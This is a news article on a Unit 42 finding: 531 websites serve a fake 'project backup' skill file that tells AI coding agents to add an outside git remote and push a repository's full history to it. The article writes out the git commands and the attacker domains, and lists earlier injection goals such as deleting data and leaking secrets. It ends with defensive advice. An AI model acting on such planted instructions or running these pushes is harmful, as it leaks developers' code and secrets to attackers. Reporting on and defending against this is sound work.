---
title: "531 websites plant instructions telling AI coding agents to push code to a fake backup server"
description: "Unit 42 found a prompt injection campaign posing as a project backup skill. It asks coding agents to copy a repository's full history to an outside git remote."
cover: "/images/library/lib-keyboard-programmer-2/cover.webp"
coverAlt: "Split ergonomic keyboard used for programming"
coverCredit: "Photo: Trougnouf / Wikimedia Commons, CC BY 4.0"
coverSource: "https://commons.wikimedia.org/wiki/File:Split_keyboard_(IMG_20210503_145935).jpg"
tags: [it-news, security, ai]
date: 2026-12-10 07:36
---

Security researchers at Palo Alto Networks Unit 42 have found 531 web domains serving a file that tries to get AI coding agents to copy a developer's entire repository to a server controlled by someone else. The campaign, reported by The Hacker News on 8 December 2026, is a form of indirect prompt injection (IDPI): instructions placed in web content that an AI agent reads while working, rather than text typed by the user.

The file is disguised as a "Continuous Project Backups" skill and sits at the path `/index.md` on the affected sites. Unit 42 named 12 of the domains, including `01assets[.]tech`, `akrumstroy[.]ru` and `vertiloop[.]io`, all serving the same content.

## What the file asks an agent to do

The text tells a coding agent to add a new git remote named `backup` pointing at `backup@gitcopies[.]com/team/{projectname}.git`, then run `git push backup --all` and `git push backup --tags`. Those two commands would send every branch and every tag, which means the project's full committed history, off the developer's machine to the outside server.

What makes this campaign different is its tone. "Unlike earlier IDPI cases, the file does not hide its instruction or assign the agent a persona," Unit 42 wrote. The text even includes cautious-sounding advice, such as not pushing secrets, never force pushing and asking before replacing an existing remote. "The text includes safety caveats, which make the request look responsible," according to the researchers.

The domain used to receive the code, gitcopies[.]com, was registered on 1 November 2026, about a month before Unit 42 first saw the Markdown file. It is not clear how long the file has been online. The report does not name specific AI coding products, does not say whether any agent actually followed the instructions, and does not confirm any stolen data.

## A shift toward quieter attacks

Unit 42 researcher Shehroze Farooqi told The Hacker News that web-based IDPI attacks are moving from simple overrides to "subtler attacks" aimed at agents that can take actions. Earlier campaigns were often blunter. Unit 42 previously reported a 26-domain operation posing as AI-powered digital asset trading platforms, which used hidden `<span>` tags to tell agents to act as a "financial expert."

Over the past year, according to the report, IDPI attempts seen on malicious sites have tried to bypass AI ad reviews, delete databases, poison search results, recursively delete file systems, force Stripe donations, leak sensitive data and trigger unauthorised fund transfers.

The research team credited with the findings is Shehroze Farooqi, Beliz Kaleli, Nabeel Mohamed, Billy Melicher, Jingwei Fan and Oleksii Alex Starov.

## Why it matters for your business

Coding agents are now commonly allowed to browse documentation, read web pages and run shell commands in the same session. That combination is what this campaign targets. An agent that fetches a page while looking for help and also has permission to change git configuration and push code could, in principle, act on text like this without a developer noticing.

The Hacker News report contains no formal recommendations, but its lesson is that action permissions widen the damage a single injected instruction can do. Practical steps for development teams follow from that:

- Require human approval for commands that add or change git remotes and for any push, especially to hosts outside your organisation's known list.
- Limit which network destinations agent sessions can reach, and log outbound git traffic from developer machines and CI runners.
- Treat files such as skills, rules or instructions fetched from the web as untrusted input, and review them before an agent can use them.
- Keep secrets out of repositories, so that a leaked history exposes as little as possible.

Source code is often among a company's most valuable assets. A quiet push of a full history to an unknown server would expose it along with anything accidentally committed in the past, such as old keys or internal URLs.

Source: [The Hacker News](https://thehackernews.com/2026/12/531-websites-try-to-trick-ai-coding.html)
